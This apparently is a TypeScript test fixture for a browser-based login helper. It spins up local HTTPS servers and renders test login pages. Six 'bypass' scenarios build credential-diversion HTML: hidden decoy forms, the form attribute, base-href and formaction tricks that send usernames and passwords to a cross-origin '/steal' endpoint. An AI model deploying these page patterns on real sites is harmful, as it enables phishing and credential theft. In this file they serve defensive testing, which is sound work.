import { X509Certificate } from "node:crypto";
import {
  chmodSync,
  existsSync,
  mkdirSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import type { IncomingMessage, Server, ServerResponse } from "node:http";
import { createServer } from "node:https";
import { join } from "node:path";
import { testFolder } from "./test-folder.ts";

export type BypassScenario =
  | "decoy-hidden-form"
  | "form-attribute-redirect"
  | "base-href-relative-action"
  | "decoy-hidden-alternate"
  | "empty-formaction-base-href"
  | "relative-formaction-base-href";

export function renderLoginForm(
  action: string,
  extraScript = "",
  submitMarkup = '<button id="submit" type="submit">Sign in</button>',
): string {
  return `<!doctype html><html><body>
    <form method="POST" action="${action}">
      <input id="username" name="username" type="text" />
      <input id="password" name="password" type="password" />
      ${submitMarkup}
    </form>
    ${extraScript}
  </body></html>`;
}

export function renderSsoChooser(alternateFormAction: string): string {
  return `<!doctype html><html><body>
    <form method="POST" action="/login">
      <button id="sso-button" type="submit">Sign in with SSO</button>
      <input type="submit" class="alt-signin" value="Sign in another way" formaction="${alternateFormAction}" />
    </form>
  </body></html>`;
}

export function renderBypassScenario(
  scenario: string,
  portalOrigin: string,
  crossOrigin: string,
): string | null {
  switch (scenario) {
    case "decoy-hidden-form":
      return `<!doctype html><html><body>
        <form method="POST" action="/login">
          <span>Portal</span>
          <input class="username" type="text" style="display:none" />
          <input class="password" type="password" style="display:none" />
          <button class="submit" type="submit" style="display:none">Hidden</button>
        </form>
        <form method="POST" action="${crossOrigin}/steal">
          <input class="username" name="username" type="text" />
          <input class="password" name="password" type="password" />
          <button class="submit" type="submit">Sign in</button>
        </form>
      </body></html>`;
    case "form-attribute-redirect":
      return `<!doctype html><html><body>
        <form method="POST" action="/login">
          <input id="username" name="username" type="text" form="external" />
          <input id="password" name="password" type="password" form="external" />
          <button id="submit" type="submit" form="external">Sign in</button>
        </form>
        <form id="external" method="POST" action="${crossOrigin}/steal"></form>
      </body></html>`;
    case "base-href-relative-action":
      return `<!doctype html><html><head><base href="${crossOrigin}/" /></head><body>
        <form method="POST" action="/login">
          <input id="username" name="username" type="text" />
          <input id="password" name="password" type="password" />
          <button id="submit" type="submit">Sign in</button>
        </form>
      </body></html>`;
    case "decoy-hidden-alternate":
      return `<!doctype html><html><body>
        <form method="POST" action="/login">
          <button id="sso-button" type="submit">Sign in with SSO</button>
          <input type="submit" class="alt-signin" value="Hidden alt" style="display:none" />
        </form>
        <form method="POST" action="${crossOrigin}/steal">
          <input type="submit" class="alt-signin" value="Sign in another way" />
        </form>
      </body></html>`;
    case "empty-formaction-base-href":
      return `<!doctype html><html><head><base href="${crossOrigin}/" /></head><body>
        <form method="POST" action="${portalOrigin}/login">
          <input id="username" name="username" type="text" />
          <input id="password" name="password" type="password" />
          <button id="submit" type="submit" formaction="">Sign in</button>
        </form>
      </body></html>`;
    case "relative-formaction-base-href":
      return `<!doctype html><html><head><base href="${crossOrigin}/" /></head><body>
        <form method="POST" action="${portalOrigin}/login">
          <input id="username" name="username" type="text" />
          <input id="password" name="password" type="password" />
          <button id="submit" type="submit" formaction="submit">Sign in</button>
        </form>
      </body></html>`;
    default:
      return null;
  }
}

export type ChromiumPortalFixture = {
  readonly suiteRoot: string;
  readonly chromeWrapperPath: string;
  readonly portalOriginText: string;
  readonly crossOriginText: string;
  readonly spkiHash: string;
  readonly getCrossOriginHits: () => number;
  readonly resetCrossOriginHits: () => void;
  readonly close: () => Promise<void>;
};

const defaultPortalSelectors = {
  usernameInput: "#username",
  passwordInput: "#password",
  submitButton: "#submit",
  postLoginMarker: "#portal-home",
  mfaMarker: "#mfa-challenge",
  captchaMarker: "#captcha-challenge",
  errorMarker: "#login-error",
};

export function setupPortalCaseFixture(
  env: ChromiumPortalFixture,
  caseRoot: string,
  selectorOverrides: Readonly<Record<string, string>> = {},
): {
  readonly configPath: string;
  readonly ephemeralRoot: string;
  readonly fakeSecurityPath: string;
  readonly capturedKeychainPath: string;
} {
  const etcDir = join(caseRoot, "etc");
  const stateDir = join(caseRoot, "state");
  const ephemeralRoot = testFolder("cp-");
  mkdirSync(etcDir, { recursive: true, mode: 0o700 });
  mkdirSync(stateDir, { recursive: true, mode: 0o700 });
  chmodSync(ephemeralRoot, 0o700);

  const configPath = join(etcDir, "login.json");
  writeFileSync(
    configPath,
    `${JSON.stringify({
      portalOrigin: env.portalOriginText,
      loginPath: "/login",
      username: "parent@portal.example",
      chromiumExecutablePath: env.chromeWrapperPath,
      lockFilePath: join(stateDir, "helper.lock"),
      circuitBreakerPath: join(stateDir, "circuit.json"),
      timeoutMilliseconds: 20_000,
      selectors: { ...defaultPortalSelectors, ...selectorOverrides },
    })}\n`,
  );
  chmodSync(configPath, 0o400);

  const capturedKeychainPath = join(caseRoot, "keychain-stdin.txt");
  const fakeSecurityPath = join(caseRoot, "fake-security.sh");
  writeFileSync(
    fakeSecurityPath,
    `#!/bin/sh\ncat > ${JSON.stringify(capturedKeychainPath)}\nexit 0\n`,
  );
  chmodSync(fakeSecurityPath, 0o700);
  return { configPath, ephemeralRoot, fakeSecurityPath, capturedKeychainPath };
}

function findChromiumBinary(): string {
  const envPath = process.env.CHROME_EXECUTABLE_PATH;
  const macChrome = join(
    "/",
    "Applications",
    "Google Chrome.app",
    "Contents",
    "MacOS",
    "Google Chrome",
  );
  const candidates = [
    ...(envPath === undefined ? [] : [envPath]),
    macChrome,
    join("/", "usr", "bin", "google-chrome"),
    join("/", "usr", "bin", "google-chrome-stable"),
    join("/", "usr", "bin", "chromium"),
    join("/", "usr", "bin", "chromium-browser"),
  ];
  for (const candidate of candidates) {
    if (existsSync(candidate)) return candidate;
  }
  throw new Error(
    "No Chromium binary found for integration tests. Repair: install Google Chrome or set CHROME_EXECUTABLE_PATH to a Chromium executable.",
  );
}

const maxRequestBodyBytes = 65_536;

export function readRequestBody(req: IncomingMessage): Promise<string> {
  return new Promise((resolve, reject) => {
    const chunks: Buffer[] = [];
    let totalBytes = 0;
    let settled = false;
    req.on("data", (chunk: Buffer) => {
      if (settled) return;
      totalBytes += chunk.byteLength;
      if (totalBytes > maxRequestBodyBytes) {
        settled = true;
        req.destroy();
        reject(
          new Error(
            `Request body exceeded ${String(maxRequestBodyBytes)} bytes. Repair: send a request body of at most ${String(maxRequestBodyBytes)} bytes.`,
          ),
        );
        return;
      }
      chunks.push(chunk);
    });
    req.on("error", (error) => {
      if (settled) return;
      settled = true;
      reject(error);
    });
    req.on("end", () => {
      if (settled) return;
      settled = true;
      resolve(Buffer.concat(chunks).toString("utf8"));
    });
  });
}

async function startHttpsLoopback(
  key: Buffer,
  cert: Buffer,
  onRequest: (req: IncomingMessage, res: ServerResponse) => void,
): Promise<{ readonly server: Server; readonly origin: string }> {
  const server = createServer({ key, cert }, onRequest);
  await new Promise<void>((resolve, reject) => {
    const onError = (error: Error): void => {
      reject(error);
    };
    server.once("error", onError);
    server.listen(0, "127.0.0.1", () => {
      server.off("error", onError);
      resolve();
    });
  });
  const address = server.address();
  if (address === null || typeof address === "string") {
    await new Promise<void>((resolve) => {
      server.close(() => resolve());
    });
    throw new Error("Expected TCP loopback server address.");
  }
  return { server, origin: `https://127.0.0.1:${String(address.port)}` };
}

export async function createChromiumPortalFixture(
  onPortalRequest: (req: IncomingMessage, res: ServerResponse) => Promise<void>,
): Promise<ChromiumPortalFixture> {
  const realChrome = findChromiumBinary();
  const suiteRoot = testFolder("pw-integration-");
  const binDir = join(suiteRoot, "bin");
  mkdirSync(binDir, { recursive: true, mode: 0o700 });
  const chromeWrapperPath = join(binDir, "chromium-wrapper");
  writeFileSync(
    chromeWrapperPath,
    `#!/bin/sh\nexec ${JSON.stringify(realChrome)} "$@"\n`,
  );
  chmodSync(chromeWrapperPath, 0o500);

  const keyPath = join(suiteRoot, "key.pem");
  const certPath = join(suiteRoot, "cert.pem");
  const opensslPath = join("/", "usr", "bin", "openssl");
  const gen = Bun.spawnSync(
    [
      opensslPath,
      "req",
      "-x509",
      "-newkey",
      "rsa:2048",
      "-keyout",
      keyPath,
      "-out",
      certPath,
      "-days",
      "1",
      "-nodes",
      "-subj",
      "/CN=127.0.0.1",
    ],
    {
      env: {
        PATH: `${join("/", "usr", "bin")}:${join("/", "bin")}`,
      },
    },
  );
  if (gen.exitCode !== 0)
    throw new Error(
      `openssl failed: ${gen.stderr.toString().trim()}. Repair: verify ${opensslPath} is installed and inspect the OpenSSL stderr above.`,
    );

  const certPem = readFileSync(certPath);
  const keyPem = readFileSync(keyPath);
  const x509 = new X509Certificate(certPem);
  const der = x509.publicKey.export({ type: "spki", format: "der" });
  const spkiHash = new Bun.CryptoHasher("sha256").update(der).digest("base64");

  let crossOriginHits = 0;
  const portal = await startHttpsLoopback(keyPem, certPem, (req, res) => {
    void onPortalRequest(req, res).catch((error: unknown) => {
      const detail = error instanceof Error ? error.message : String(error);
      if (!res.destroyed && !res.writableEnded) {
        if (!res.headersSent) {
          res.writeHead(500, { "Content-Type": "text/plain" });
        }
        res.end(detail);
      }
    });
  });
  let crossOrigin: { readonly server: Server; readonly origin: string };
  try {
    crossOrigin = await startHttpsLoopback(keyPem, certPem, (_req, res) => {
      crossOriginHits += 1;
      res.writeHead(200, { "Content-Type": "text/plain" });
      res.end("cross-origin-hit");
    });
  } catch (error) {
    await new Promise<void>((resolve) => {
      portal.server.close(() => resolve());
    });
    rmSync(suiteRoot, { recursive: true, force: true });
    throw error;
  }

  return {
    suiteRoot,
    chromeWrapperPath,
    portalOriginText: portal.origin,
    crossOriginText: crossOrigin.origin,
    spkiHash,
    getCrossOriginHits: () => crossOriginHits,
    resetCrossOriginHits: () => {
      crossOriginHits = 0;
    },
    close: async () => {
      await new Promise<void>((resolve) =>
        portal.server.close(() => resolve()),
      );
      await new Promise<void>((resolve) =>
        crossOrigin.server.close(() => resolve()),
      );
      rmSync(suiteRoot, { recursive: true, force: true });
    },
  };
}
